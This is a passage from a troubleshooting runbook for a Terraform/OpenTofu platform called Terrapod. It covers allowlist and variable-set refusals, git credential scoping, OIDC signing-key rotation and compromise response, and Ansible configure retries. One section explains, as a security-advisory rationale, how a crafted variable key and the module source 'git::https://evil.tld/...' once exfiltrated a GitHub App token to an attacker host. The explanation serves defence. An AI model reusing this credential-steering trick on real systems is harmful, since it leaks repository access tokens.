   | `fields-present` | The secret exists but lacks a field the reference names. `keys` lists what is there (kv-v2 only) |
   | any step `unknown` | The server could not answer. Go back to step 1 |

   A dynamic engine is never read by a check, because every read would mint a
   credential. For one, a `readable` pass is as far as the check goes. If the
   run still fails, the run's own error names the field.

### Resolution

Fix what the failing step names: the network path, CA, role bindings, policy,
allow-list or reference. For a sealed server, unseal it. Runs held in `queued`
are re-claimed automatically and need nothing more.

### Verification

Press **Check** again and confirm every step passes, then re-queue the errored
run. On the status page, the next sample should show the instance reachable
with a working login.

---

## A workspace write is refused with a 403 about a variable set

Creating or updating a workspace returns **403** with a message naming one or
more variable sets, saying the change would make the workspace match their
assignment rule.

This is working as intended. An assignment rule selects on attributes the
workspace's own owner controls — labels, name, execution mode, agent pool, engine
version, VCS connection — and a variable set has no per-set permissions, so the
match itself would be the grant. A caller who is **not** a platform admin
therefore may not **grow** the set of rule-assigned variable sets reaching a
workspace. (GHSA-49q6-pm68-3xgw)

**It is scoped to sets that hold a secret.** The refusal fires only when a set the
workspace newly matches carries a `sensitive` variable or one resolved through
OpenBao/Vault — the reported impact. A rule-assigned set of plain configuration
still joins automatically, because that is the feature working, and a guard that
refused every match would also refuse the documented self-service workflow and
every service-catalog item whose labels match a rule.

**Two rule dimensions are refused outright.** `drift_status` and `locked` are
platform state a workspace's own owner can move — through `dismiss-drift`, through
disabling drift detection, and through lock/unlock, none of which is a variable-set
write — so a rule selecting on either is rejected with `422`, and a rule stored
before this release that names one matches nothing. Select on something an admin
controls, such as labels. The same two are refused inside an `exclude` entry (an
owner could otherwise opt their own workspace out of the set), and an `exclude`
that cannot be parsed makes the whole rule match nothing.

**It is a behaviour change**, so expect it on first upgrade from any self-service
workflow that created workspaces carrying labels a rule-scoped set selects on,
and from a non-admin running the OpenTofu/Terraform provider.

### Symptoms

- `403` on `POST /api/v2/organizations/default/workspaces` or
  `PATCH /api/v2/workspaces/{id}`, detail beginning "This change would make the
  workspace match the assignment rule of variable set …"
- No workspace is left behind by a refused create — the change is rolled back
- The API server log carries `refused a workspace change that would pull in a
  rule-assigned variable set`, with the actor and the set names
- A non-admin `tofu apply`/`terraform apply` of `terrapod_workspace` fails on the
  create or the update, not on the plan

### Diagnosis

1. **Read the message.** It names the variable sets, which is what you need to ask
   about. The names are not secret; the values are.

2. **Find the rule that is matching.** Admin only:

   ```zsh
   curl -sH "Authorization: Bearer $TOKEN" \
     "$TERRAPOD/api/terrapod/v1/varsets/<varset-id>/relationships/workspaces"
   ```

   and from the set itself, `assignment-rule` on
   `GET /api/v2/organizations/default/varsets`. Compare its dimensions against
   the attributes the refused request was setting.

3. **Work out which attribute did it.** The usual suspects are the ones a rule can
   select on: `labels`, `name`, `execution-backend`, `execution-mode`,
   `terraform-version`, `engine-version`, `agent-pool-id`/`agent-pool-ids`,
   `vcs-connection-id` (as attribute *or* relationship), `vcs-repo-url` and
   `owner-email`.

   But do **not** read that as a closed list — the guard is a *denylist* and fails
   open on purpose. It skips the check only for attributes proven unable to move a
   rule dimension (`description`, `auto-apply`, `slack-channel`, `debug-mode` and
   about twenty others); **anything outside that list triggers it**, including an
   attribute added after the list was written, and **any relationship in the body
   triggers it unconditionally**. An allowlist of triggering keys was tried first and
   was the bug: a new attribute silently escaped the check.

   So a refusal on a seemingly unrelated edit is expected behaviour, not a puzzle —
   the request still has to *grow* the set of secret-bearing rule-assigned sets to be
   refused, which step 4 is how you confirm.

4. **Confirm it is growth, not membership.** These are all still allowed, so if
   one of them is being refused, that is a bug worth reporting:

   | Allowed | Why |
   |---|---|
   | An edit to a workspace that **already** matches | The test is growth, not presence |
   | **Dropping** a label that was pulling a set in | Shrinking is a de-escalation |
   | Matching a **global** set | It already reaches every workspace |
   | Matching an **explicitly assigned** set | An admin assigned it to this workspace deliberately |

5. **Check what the workspace receives today**, which answers "where did this
   variable come from". Needs only `workspace:read`:

   ```zsh
   curl -sH "Authorization: Bearer $TOKEN" \
     "$TERRAPOD/api/terrapod/v1/workspaces/<workspace-id>/varsets"
   ```

   Each entry's `assignment-source` is `explicit`, `global` or `rule`.

### Resolution

Pick whichever matches the intent — the first two are the right answers, and the
third is the one to reach for only when the rule itself is wrong:

1. **A platform admin makes the change.** An admin is exempt, because an admin can
   already read every variable set and so has nothing to escalate to. Right answer
   when the workspace genuinely should receive the set.
2. **A platform admin assigns the set to the workspace explicitly**
   (`POST /api/v2/varsets/{id}/relationships/workspaces`). The caller can then set
   whatever attributes they like, because an explicit assignment does not count as
   growth. Right answer when a team should own the workspace day to day.
3. **Change the attribute so it does not match** — pick a different label value or
   name. Right answer when the match was accidental, which it often is where a
   rule selects on a broadly-used label such as `env`.

If the refusal revealed that a rule is **wider than intended**, treat it as the
more serious finding and narrow the rule: see
[A variable set is applying to workspaces I did not expect](#a-variable-set-is-applying-to-workspaces-i-did-not-expect).
A set whose rule was too wide for a while should have its credential rotated.

For a self-service workflow that is now blocked wholesale, prefer giving the
affected workspaces an explicit assignment over granting the caller admin.

### Verification

Re-send the refused request and confirm a `201`/`200`. Then confirm the workspace
receives what you expect:

```zsh
curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/terrapod/v1/workspaces/<workspace-id>/varsets"
```

The same resolver backs this view and run-time injection, so what is listed is
what the next run receives.

---

## A run cannot fetch its repository

A run errors before it plans, with a message saying the VCS connection is
restricted to specific repositories and the workspace's repository is not one of
them — or `GET …/vcs-refs` returns **403** and the branch/tag picker in the run
dialog will not populate.

This is the repository allowlist on the VCS connection. `allowed-repositories` is
empty by default and empty means any repository the credential can reach, so this
only appears once an operator has narrowed a connection — and it is **expected**
immediately afterwards for any workspace already pointing outside the new
patterns, because narrowing does not rewrite stored workspace rows.
(GHSA-v8g7-pqrj-8mcm)

### Symptoms

- A run errors with `VCS connection vcs-… is restricted to specific repositories
  and '…' is not one of them`, with no plan output
- `GET /api/terrapod/v1/workspaces/{id}/vcs-refs` returns **403** with the same
  shape of message, naming the allowed patterns
- Workspace `PATCH` returns **403** on an otherwise valid edit, because the
  allowlist is re-checked on every update that leaves a connection attached
- Polling-driven runs keep failing on each cycle; nothing is cloned
- **No HTTP error anywhere, but the workspace stops picking up commits.** The
  allowlist is also enforced inside the two functions that use the credential, so a
  VCS poll cycle or a drift check refuses the clone with nothing to return a 403 to.
  Look for `its credential will not be used to clone it` in the API logs, naming the
  connection and the `owner/repo` it refused. This is the case to know about, because
  the workspace simply goes quiet
- A minted `git_http_auth` credential fails the run with `a credential installed for
  '…' would reach more than those` — a **different** problem, below

Distinguish this from the other 403 on the same resource: *"Not authorized to use
VCS connection vcs-…"* is a **claim** problem (who may name the connection), not a
scoping one. The two have different remedies, which is why the messages differ —
for the claim case see
[vcs-integration.md → Naming a VCS connection](vcs-integration.md#naming-a-vcs-connection-is-authorized).

### Diagnosis

1. **Read the patterns out of the message.** It lists up to five, then a count of
   the rest.

2. **Compare them against the workspace's URL.** Admin only for the connection:

   ```zsh
   curl -sH "Authorization: Bearer $TOKEN" \
     "$TERRAPOD/api/terrapod/v1/vcs-connections/vcs-<id>" \
     | jq '.data.attributes["allowed-repositories"]'
   ```

   A pattern is matched against **both** the full URL as stored and the
   `owner/name` path with any `.git` suffix removed, so `platform-team/*` matches
   `https://github.example.com/platform-team/service.git`.

3. **Check the three things that most often explain a surprising non-match:**

   | Cause | Example |
   |---|---|
   | **Case.** Patterns are case-sensitive | `Platform-Team/*` does not match `platform-team/service` |
   | A pattern pinned to a **host** that no longer matches | `https://github.example.com/org/*` against a workspace URL stored in SSH form |
   | A **blank** repository URL on the workspace | A narrowed connection refuses an empty target rather than allowing it |

   Note `*` **crosses `/`**, so `platform-team/*` does match a nested subgroup
   path — a too-deep path is rarely the cause.

4. **Find every workspace on the connection that is now out of scope**, since the
   one that errored is unlikely to be the only one:

   ```sql
   SELECT w.name, w.vcs_repo_url
   FROM   workspaces w
   JOIN   vcs_connections c ON c.id = w.vcs_connection_id
   WHERE  c.name = '<connection-name>'
   ORDER  BY w.vcs_repo_url;
   ```

5. **If nothing looks narrowed at all**, confirm you are looking at the right
   failure. A connection with `allowed_repositories = '[]'` enforces nothing, and
   an ordinary clone failure (a revoked credential, a provider outage, a renamed
   repository) reports the provider's own error instead.

### Resolution

- **The workspace is legitimate** → a platform admin widens the connection's
  patterns. Send the whole list; the attribute replaces rather than appends:

  ```zsh
  curl -X PATCH "$TERRAPOD/api/terrapod/v1/vcs-connections/vcs-<id>" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/vnd.api+json" \
    -d '{"data": {"type": "vcs-connections", "attributes": {
          "allowed-repositories": ["platform-team/*", "shared/terraform-modules"]}}}'
  ```

- **The workspace should use a different connection** → repoint it, which needs a
  claim to the new connection and brings its allowlist with it.
- **The workspace should not exist** → the allowlist caught something real.
  Investigate who created it and what it pointed at before deleting it.
- **You need the restriction gone entirely** → send `"allowed-repositories": []`,
  which restores "any repository the credential can reach". Prefer widening over
  clearing.

Omitting the attribute from a `PATCH` leaves it unchanged, so an unrelated edit to
the connection cannot clear it by accident.

### Verification

Re-queue the run and confirm it reaches `planning`. The refs endpoint is the
quicker check, since it exercises the same allowlist at workspace-read:

```zsh
curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/terrapod/v1/workspaces/<workspace-id>/vcs-refs"
```

A `200` carrying branches and tags means the workspace is inside the connection's
scope again. Re-run the query in step 4 to confirm no other workspace on the
connection is still outside it.

### Prevention

Before narrowing a connection, run the query in step 4 and widen the patterns to
cover every repository already in use; then remove entries as those workspaces are
retired. See
[security-hardening.md → Scope every VCS connection](security-hardening.md#scope-every-vcs-connection-to-an-owner-and-a-repository-set).

## A minted git credential is refused for naming the wrong host

A run fails with `git credential scope '…' names host '…', but VCS connection vcs-…
serves '…'`.

The variable's key is the scope the runner installs the token at, written verbatim
into a git `[credential "https://<key>"]` section — so git sends that token to
whatever host the key names. A credential minted from a connection is therefore only
ever installed for **that connection's own host**, whatever the repository allowlist
says, and **whether or not an allowlist is set at all**.

**Fix the key's host.** For a GitHub connection that is `github.com`, or your GitHub
Enterprise host — note the connection's `server-url` holds the **API** base
(`https://ghe.example.com/api/v3`), while the key needs the git host
(`ghe.example.com`). For GitLab the `server-url` host is the git host directly.

If you genuinely need to authenticate to a different host, that is what a `static`
credential is for: supply a token you have scoped yourself, and it is not checked
against the connection. (GHSA-v8g7-pqrj-8mcm)

### Why this is not negotiable

The check is why a workspace variable cannot be used to exfiltrate a connection's
credential. The mint path deliberately skips the connection-authorization check for
the workspace's **own** connection, so anyone who can write a workspace variable
chooses the key — and before this release a key of `evil.tld/myorg` passed a
connection restricted to `myorg/*`, installed the GitHub App installation token for
`evil.tld`, and a module source of `git::https://evil.tld/myorg/x.git` in the
workspace's own configuration sent it there. That token carries `contents: read`
across the whole installation.

## A minted git credential is refused for being too broadly scoped

A run fails during `init` — or at variable resolution, before `init` — with
`git credential '…' references VCS connection vcs-…: … a credential installed for
'…' would reach more than those`.

This is the repository allowlist again, but the subject is **the variable's key**,
not the workspace's repository. A `git_http_auth` variable sourced from a VCS
connection is installed by the runner as a git `[credential "https://<key>"]`
section, and git applies such a section by host **and path prefix**. So a key of
`github.com` installs the token for the whole host, and the workspace's own
configuration can then clone anything that credential reaches — which is why the
allowlist has to bound the key rather than the repository the workspace happens to
be configured with. (GHSA-v8g7-pqrj-8mcm)

### Symptoms

- The message names a **key**, says "a credential installed for", and mentions
  "path prefix" — the plain repository refusal says "and '…' is not one of them"
- It appears for a workspace whose own repository **is** inside the allowlist, which
  is what makes it confusing: the workspace is in scope and the credential is not
- Only `source = "vcs_connection"` credentials are affected. A `static` credential
  carries a token you scoped yourself and is never checked against the allowlist

### Diagnosis

Read the variable's key and the connection's patterns:

```zsh
curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/terrapod/v1/workspaces/<workspace-id>/vars" \
  | jq -r '.data[] | select(.attributes.category=="git_http_auth")
           | "\(.attributes.key)"'

curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/terrapod/v1/vcs-connections/<connection-id>" \
  | jq -r '.data.attributes["allowed-repositories"]'
```

A key is accepted when every repository it could reach is inside the allowlist. So
`github.com/myorg` is accepted by `myorg/*` or by `myorg`, and refused by
`myorg/safe` — because the key covers all of `myorg` and the pattern covers one
repository. A bare `github.com` is refused by anything narrower than `*`.

### Resolution

**Narrow the key, which is almost always the right fix.** Set it to the owner or the
repository the credential is actually for:

| key | reaches | accepted by |
|---|---|---|
| `github.com` | the whole host | `*` only |
| `github.com/myorg` | everything under `myorg` | `myorg`, `myorg/*` |
| `github.com/myorg/safe` | that repository | `myorg/safe`, `myorg/*` |

The alternatives are to widen `allowed-repositories` on the connection, which
widens it for every workspace using that connection, or to switch the variable to
`source = "static"` with a token you have scoped yourself — which is the better
answer when the credential genuinely needs reach the connection should not have.

### Verification

Re-queue the run and confirm it reaches `planning`. The refusal happens while the
server resolves variables, so it fails fast and the message names the key it
refused — a run that gets past `init` has the credential it needs.

## A run's logs never appear, and the listener looks healthy

The listener logs `Kubernetes refused a diagnostic read; this will not resolve on
its own -- check the listener's RBAC and namespace`, at **error**, with the status
and the Job name. The run itself proceeds — the Job runs, the reconciler drives it
to a terminal state — but the streaming log view stays empty.

That is a permissions or namespace problem rather than a run problem: the listener
can create the Job and cannot read the pod. The two are separate RBAC verbs, so a
Role that grants `batch/jobs` without `pods` and `pods/log` produces exactly this.

**It was silent until #2246.** The read swallowed the API's refusal and returned an
empty string, which the caller could not tell from "the container has not started
yet" — so a permanent misconfiguration presented as a pod perpetually starting, and
nothing was logged at any level. The distinction is now made at the point of
refusal: `401` and `403` are errors, because no amount of waiting grants a
permission; `404` and `400` stay at debug, because they are the ordinary shape of a
pod that does not exist yet or a container still being created.

### What to check

The listener's Role in the namespace its Jobs run in — `listener.runnerNamespace`,
which is not necessarily the release namespace:

```sh
kubectl auth can-i --as=system:serviceaccount:<ns>:<listener-sa> get pods/log -n <runner-ns>
kubectl auth can-i --as=system:serviceaccount:<ns>:<listener-sa> list pods -n <runner-ns>
```

Both must be `yes`. The chart's own `rbac-listener.yaml` grants them; a deployment
that supplies its own Role, or sets `namespace.createRunner: false` and creates the
runner namespace by hand, is where they go missing.

A `404` at debug on the same line needs nothing: the pod has not been created yet,
or it has already been collected. If logs never arrive and you see only `404`, the
Job is not producing a pod at all — that is [Listener Offline](#listener-offline)
or a scheduling problem, not this.


---

## A listener re-join logs an orphaned name and gets a new id

The API logs `listener name maps to a record that no longer exists; registering
fresh rather than adopting an unverifiable id`, and the listener appears in the pool
with a new id while the old one disappears from the list.

This is expected and self-healing. A listener's name → id mapping and its own record
are separate Redis keys with the same TTL, refreshed together by every heartbeat. If
they diverge — an eviction under memory pressure, a cluster failover losing one slot,
or the pipeline that writes them partially applying, which it can because the two
prefixes hash to different slots in cluster mode — the name points at a record that
is gone. Terrapod will not adopt that id, because there is no way to read which pool
owned it, and writing the joining pool's id into it is precisely the cross-pool
redirect the join check exists to refuse. (GHSA-vr88-c3hx-xr4h)

### What to check

Nothing, if it happens once. The listener re-registers, the stale name key is
overwritten, and runs dispatch normally. If it repeats on every join, the Redis
instance is losing keys — check `maxmemory-policy` (it should not be an `allkeys-*`
eviction policy; Terrapod's keys all carry their own TTLs) and the instance's
eviction counters.

Distinguish it from the refusal on the same path: `A listener named '…' is already
registered to a different agent pool` is a **409** and is not self-healing. That one
means two pools are using the same listener name, which has no legitimate meaning —
rename one listener, or delete the registration from the pool that holds it.


---

## Rotating the OIDC issuer signing key

The key behind [per-workspace cloud identity](cloud-identity.md). This is a
planned procedure, not a failure scenario — but it touches a **published trust
root**, so the clouds' own JWKS caches are part of the system and the two
configured windows exist because of them.

Not applicable to a deployment that supplies its own key
(`api.oidcSigningKey.existingSecret`): the rotate endpoint returns `409` there,
and rotating means replacing that Secret and restarting the API.

### What the two windows mean

| Setting | Default | What it governs |
|---|---|---|
| `key_propagation_seconds` | 600 | How long the new key is published **before it starts signing**, so no token is signed with a key the clouds have not fetched. **The retired key keeps signing across this window** — it is still in the published JWKS, so its tokens verify |
| `retired_key_grace_seconds` | 3600 | How long the previous key **stays published** after being retired, because the tokens it already signed are still inside their own `token_ttl_seconds` |

Only the operator knows how long their clouds cache, which is why both are
configuration rather than constants. Two constraints:

- **`retired_key_grace_seconds` > `token_ttl_seconds`**, or a token signed moments
  before a rotation stops verifying while still inside its own lifetime. **This one
  is enforced** — the API refuses to start otherwise.
- **`retired_key_grace_seconds` > `key_propagation_seconds`**, because the retired
  key is what carries the signing load until the new one activates. **This one is
  not enforced**: set it wrongly and the rotation signs with a key the clouds
  cannot yet verify, with no error at `helm upgrade`.

Both are guidance for a *routine* rotation. **`0` is a legitimate value for either**,
and `0`/`0` together is the emergency response to a compromised key — sign with the
new key now, stop publishing the old one now, and accept that tokens already in
flight stop verifying. See [the compromised-key
runbook](#the-oidc-issuer-signing-key-is-compromised).

A rotation needs no downtime and no coordination with the clouds: the handover
happens on its own, and at no point is a token signed with a key that is not
already published.

### Procedure

1. **Record what is published now**, so you can tell the new key from the old:

   ```sh
   curl -s -H "Authorization: Bearer $TERRAPOD_TOKEN" \
     https://terrapod.example.com/api/terrapod/v1/oidc/signing-keys \
     | jq '{signing: .meta["signing-kid"], keys: [.data[].attributes]}'
   ```

2. **Rotate:**

   ```sh
   curl -sX POST -H "Authorization: Bearer $TERRAPOD_TOKEN" \
     https://terrapod.example.com/api/terrapod/v1/oidc/signing-keys/actions/rotate | jq .
   ```

   `201` with the new `kid`, its `created-at` and its `activates-at`. The
   `activates-at` value is when it starts signing; until then the key you
   recorded in step 1 is still doing it, which is why the admin listing still
   reports that older `kid` as `signing: true`. That is correct, not a failed
   rotation.

3. **Confirm the new key is in the published JWKS** — this is what the clouds
   read, and it is a different surface from the admin endpoint above:

   ```sh
   curl -s https://terrapod-webhooks.example.com/.well-known/jwks.json | jq '.keys[].kid'
   ```

   Both the new and the retired `kid` should be listed. Fetch it from **outside**
   your network, over the public issuer hostname, not from inside the cluster —
   an in-cluster fetch proves nothing about what a cloud can reach.

4. **Run a federated plan** on a workspace that names audiences, and confirm it
   reaches the cloud. This is the only check that exercises the whole path
   (mint → token file → provider → exchange).

5. **After `key_propagation_seconds`**, confirm the handover happened: the admin
   listing should now report the **new** `kid` as `signing: true`. Run another
   federated plan — this is the first one signed with the new key, so it is the
   one that proves the clouds picked it up.

6. **After `retired_key_grace_seconds`**, confirm the retired key has dropped out
   of the JWKS. Re-run step 3; only the new `kid` should remain. The set is
   re-read by a periodic task, so a rotation on one replica reaches the others
   without a restart.

### Verification

```sh
# The admin view: exactly one key reports signing: true
curl -s -H "Authorization: Bearer $TERRAPOD_TOKEN" \
  https://terrapod.example.com/api/terrapod/v1/oidc/signing-keys \
  | jq '[.data[] | select(.attributes.signing)] | length'   # => 1

# The public view agrees with it
curl -s https://terrapod-webhooks.example.com/.well-known/jwks.json \
  | jq '[.keys[].kid]'
```

A token's header carries the `kid` it was signed with, and `kid` is an RFC 7638
thumbprint of the key itself — so the value in a token header, in the JWKS, and
in the admin listing are all the same string, and a mismatch is conclusive rather
than suggestive.

### A cloud starts rejecting tokens after a rotation

**Symptoms.** Federated runs fail at provider init or at assume-role time, with
an error from the *cloud*, not from Terrapod — an invalid identity token, an
unknown key id, a signature that cannot be verified. Runs on non-federated
workspaces are unaffected, because they never ask for a token.

**Diagnosis.** Work from the outside in; the failure is almost always a cache or
a URL mismatch, not the key.

1. **Is the signing key in the published JWKS?** Compare the `kid` the admin
   endpoint reports as `signing: true` against
   `/.well-known/jwks.json`. If the signing `kid` is absent from the JWKS, the
   clouds cannot verify anything it signs.
2. **Is the cloud's cached copy stale?** The cloud fetched the JWKS before the
   rotation and has not re-fetched. Nothing in Terrapod can force it. Normally
   the two windows cover this — the retired key signs until the new one has
   propagated, and stays published after — so suspect it where a cloud caches
   for longer than `key_propagation_seconds`, which is the knob to raise.
3. **Does `iss` still match?** `curl -s …/.well-known/openid-configuration | jq
   .issuer` must equal what the cloud is configured with, character for
   character, trailing slash included. If `public_url` is empty the issuer is
   derived from `webhookIngress.hostname` and falls back to `external_url`, so a
   change to either can move it under you — that produces the same
   token-rejected symptom with nothing wrong with the key.
4. **Check the API log** for either of two warnings, both of which mean the
   windows did not cover you:
   - `No OIDC signing key is active and no retired key is still published;
     signing with the newest even though the clouds may not hold it yet` —
     reached when no retired key is still published, so
     there was nothing to sign with but the un-propagated one. In practice this
     means `retired_key_grace_seconds` is shorter than the time between two
     rotations: **raise it**, and do not rotate twice inside that window.
   - `Every OIDC issuer signing key is retired` — a different and more serious
     state; see Resolution.

**Resolution.**

- **Stale cache, which is most cases:** make the cloud re-fetch. On AWS, updating
  the IAM OIDC identity provider's thumbprint list forces a refresh; on GCP and
  Azure the pool provider or federated credential can be re-read the same way. If
  the cloud offers no lever, the cache expires on its own — the retired key stays
  published for `retired_key_grace_seconds`, which is the window that covers
  exactly this, so **raise `retired_key_grace_seconds` before the next rotation**
  rather than rotating again now.
- **Issuer URL moved:** set `api.config.auth.oidc_issuer.public_url` explicitly
  so it stops being derived, and reconcile the cloud's configured issuer to
  match. Do not change it in one place only.
- **Every key retired** (`Every OIDC issuer signing key is retired` at startup):
  rotate to create one, or supply your own via
  `api.oidcSigningKey.existingSecret`. This is reachable only by retiring the
  last key by hand.

  **The API does NOT refuse to start, and this is the trap in diagnosing it.**
  Startup initialisation is deliberately tolerant — a deployment that has not
  opted in must not be blocked from starting — so the failure is a single
  `warning` and the pod goes **Ready**. There is no crash-loop to find. What you
  see instead is `/.well-known/openid-configuration` and `/.well-known/jwks.json`
  answering **503** while every other route serves normally, and every federated
  run failing inside its cloud's token exchange. Check the two issuer documents
  directly rather than the pod's status; the rotation below works precisely
  because the API is up.
- **Do not rotate again to fix a rotation.** A second rotation adds a third key
  and retires the one the clouds may just have picked up, which makes the window
  worse rather than shorter.

**Verification.** A federated plan on an affected workspace reaches the cloud,
and `GET /api/terrapod/v1/oidc/signing-keys` shows one key with
`signing: true` whose `kid` appears in the public JWKS.

## The OIDC issuer signing key is compromised

The private half of the issuer signing key is the highest-consequence secret
[per-workspace cloud identity](cloud-identity.md) adds: whoever holds it can mint a
token claiming **any workspace and any phase**, and every cloud federated to this
issuer will accept it. Treat it as you would a root cloud credential.

**A normal rotation is the wrong response.** It is designed for a handover with no
downtime, so it deliberately keeps the outgoing key signing for
`key_propagation_seconds` (default 600) and published for
`retired_key_grace_seconds` (default 3600) afterwards. Run it on a compromised key
and that key stays usable by the attacker for the best part of an hour.

### Immediate containment

The fastest way to stop the issuer being trusted at all is to **remove the trust at
the cloud**, not at Terrapod: delete or disable the OIDC provider / federated
credential in each affected account. That takes effect immediately, needs no
Terrapod change, and does not depend on any cache expiring. Do this first if the
exposure is confirmed; federated runs fail until it is restored, which is the point.

### Then, in Terrapod

Set both windows to zero and roll the API, so the replacement key signs at once and
the compromised one stops being published at once:

```yaml
api:
  config:
    auth:
      oidc_issuer:
        key_propagation_seconds: 0
        retired_key_grace_seconds: 0
```

Then rotate:

```zsh
curl -fsS -X POST -H "Authorization: Bearer $TERRAPOD_TOKEN" \
  "$TERRAPOD_URL/api/terrapod/v1/oidc/signing-keys/actions/rotate"
```

Restore the defaults afterwards, in a separate change — zero windows make every
later routine rotation break tokens in flight.

**One rotation is enough, and rotating twice is safe.** A rotation retires *every*
key that was not already retired, not only the one currently signing, so it cannot
leave a key published with no retirement date for any grace window to measure. It
also takes an advisory lock, so two replicas — or an operator and a retry —
rotating at once cannot each leave their own key behind.

**A replica that cannot reach the database stops serving expired keys**, rather
than holding its last key set indefinitely. It filters the grace window every time
it answers, so with `retired_key_grace_seconds: 0` the compromised key leaves its
JWKS at once even on a replica that never saw the rotation. Such a replica then
answers 503 on both issuer documents and refuses to mint, which is the correct
direction during an incident: a run fails rather than presenting an identity you
have withdrawn, and the thirty-second refresh task recovers the process as soon as
the database is reachable. Note the cloud-side cache caveat below still applies —
un-publishing a key is not the same as it being untrusted.

**If the deployment signs with an operator-supplied key**
(`api.oidcSigningKey.existingSecret`), the rotate endpoint answers **409**: the key
is yours, and so is replacing it. Generate a new RSA key, update the Secret, and
roll the API. **Do not stage it through `nextExistingSecret` during a
compromise** — that exists to publish an incoming key *alongside* the outgoing
one, which during an incident means going on publishing the compromised key for
as long as the staging lasts. Staging is for a planned change; a compromise wants
the cutover, and the window it costs. **Roll it yourself** — do not rely on the
`checksum/oidc-signing`
annotation to do it for you. The annotation is computed inside a `lookup`, so it
renders under `helm install`/`upgrade` and renders **nothing** under `helm
template`, which is what Argo CD and Flux run; `deployment-api.yaml` says so in its
own comment. And even where it does render, a rolling update serves two different
JWKS documents from different pods until the roll completes — and in a cutover
like this one, where you are deliberately not staging, each of those documents
holds a single key, so which one a cloud fetches mid-roll decides whether it can
verify. Expect a window, and plan the cutover around it rather than assuming
there is none.

### What this cannot do

- **Tokens already minted stay valid until they expire** (`token_ttl_seconds`,
  default 900). They are bearer credentials for a cloud role; nothing in Terrapod
  can recall one. Containment at the cloud is what bounds this.
- **A cloud that has cached the JWKS may keep accepting the compromised key** until
  its own cache expires, on its own schedule. Terrapod serves the key set with a
  `Cache-Control` max-age of half `key_propagation_seconds` — but that value has a
  **60-second floor**, so even at `key_propagation_seconds: 0` a compliant cache is
  told it may hold the old key set for another minute, and a provider is free to
  ignore the header entirely. Un-publishing a key is not the same as it being
  untrusted, which is why cloud-side containment comes first.

### Afterwards

Rotate anything the same exposure may have reached — the database encryption key if
the leak was a database copy, API tokens if it was a backup — and check
`audit_logs` for `oidc` activity you cannot account for. A minted token does not
appear there once it leaves Terrapod, so the cloud's own logs (CloudTrail, Entra
sign-in logs, GCP audit logs) are the authority on what it was used for.

---

## A configure never started: the execution environment did not become ready

A configure runs the playbook in an **execution environment** — a container image
carrying one `ansible-core` line — started as a sidecar beside the orchestrator.
If that image cannot be pulled, or its startup probe never passes, the Job's own
counters still call the pod "active", so without the dedicated check below the run
would hang to the one-hour stale timeout and report nothing actionable.

### Symptoms

- A configure sits in `configuring` and produces no task output.
- The run errors with one of:
  - `<image> did not become ready within <N>s — … Its startup probe asserts ansible-playbook, ansible-galaxy, ssh and git are on PATH; an image missing one never passes. Raise runners.eeStartupTimeoutSeconds if the image is simply slow to pull.`
  - `The runner pod could not start: … Check that <image> exists, that its reference is correct, and that the cluster can pull it (imagePullSecrets for a private registry).`
- The message **names the image**, which is the point: the reference comes from a
  workspace setting or an operator's own registry, so "a pod is Pending" would not
  be actionable.

### Diagnosis

1. **Read which of the two messages it is.** "Did not become ready" means the pod
   started and the probe did not pass — an image problem or a slow pull. "Could not
   start" is terminal: the init container never ran at all, which is almost always
   the pull.
2. **Decide whether the image is yours or ours.** A workspace naming an
   `ansible-version` gets a Terrapod-published image; one naming an
   `ansible-execution-environment` label gets whatever the operator mapped that
   label to in `api.config.ansible.execution_environments`. An operator-supplied
   image is trusted code and is **not** covered by the release re-scan.
3. **For a pull failure**, confirm the cluster can reach the registry and that
   `imagePullSecrets` is set for a private one — it is pod-level, so it covers the
   sidecar as well as the runner.
4. **For a probe failure**, run the image's contract by hand: the probe asserts
   `ansible-playbook`, `ansible-galaxy`, `ssh` and `git` are on `PATH`, and that
   `ansible` is runnable **as the image's own uid**. An image that works as root
   and not as its runtime user fails here.
5. **Rule out slowness before changing the image.** A large environment landing on
   a cold node legitimately takes time; that is what the timeout is for.

### Resolution

- **Slow pull:** raise `runners.eeStartupTimeoutSeconds`.
- **Wrong reference:** correct the workspace's `ansible-version`, or the label
  mapping in `api.config.ansible.execution_environments`.
- **Private registry:** set `imagePullSecrets`.
- **Operator-supplied image missing a binary:** add it, or switch the workspace to
  a published line while the image is fixed.

### Verification

- A new configure leaves `configuring` and produces task output.
- The run's Hosts tab appears, which it only does once there are host results.

---

## A configure reports hosts as "not reached"

**This is not a host that passed, and it is the most important thing to read
correctly on the Hosts tab.**

### Symptoms

- The Hosts tab shows one or more hosts as **not reached**, with **empty**
  counters rather than zeros.
- The `PLAY RECAP` in the log names **fewer hosts** than the inventory does.

### Diagnosis

Ansible reports only the hosts it got to. Under `serial:` with
`any_errors_fatal:`, a failure in the first batch ends the play and the hosts in
every later batch appear in **no event and in no recap at all**. Terrapod
therefore builds the table as the union of what Ansible reported and what the
run's own resolved inventory named, and shows the difference as "not reached" —
with empty counters deliberately, because zero is a measurement and this is the
absence of one.

Without that, a run that aborted after one host of fifty would read as a clean
one-host success.

1. **Find the real failure**, which is in an *earlier* batch — the first host with
   `failed`, not the ones that were never attempted.
2. **Distinguish unreachable from failed**, because they mean different things: a
   host Ansible could not connect to is `unreachable`, a host whose task failed is
   `failed`, and `ignore_unreachable` applies only to the first.

### Resolution

Fix the earlier failure, then re-run against the **outstanding hosts only** (next
entry) rather than against the whole inventory.

### Verification

- The re-run's recap names the hosts that were previously not reached.
- No host remains in the "not reached" state.

---

## A configure failed partway: retrying only the outstanding hosts

### Symptoms

- A configure ended `errored` or was cancelled, with some hosts done and some not.
- Re-running the whole inventory would redo work that already succeeded.

### Diagnosis

Because the outcome is per host, so is the retry. Terrapod records which hosts are
outstanding — those the run targeted and did not complete, which includes hosts
that were never reached as well as hosts that failed. A **cancelled** configure is
a partial configure and retries the same way: on cancellation Ansible is signalled
**once**, stops at the task it is on, and the run reports that it was interrupted
rather than that the playbook failed.

### Resolution

Retry with `only-outstanding-hosts`:

```sh
curl -X POST ".../api/v1/runs/{id}/actions/retry" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/vnd.api+json' \
  -d '{"only-outstanding-hosts": true}'
```

**A run with nothing outstanding is refused rather than quietly re-run**, so a
retry cannot silently become "do it all again".

### Verification

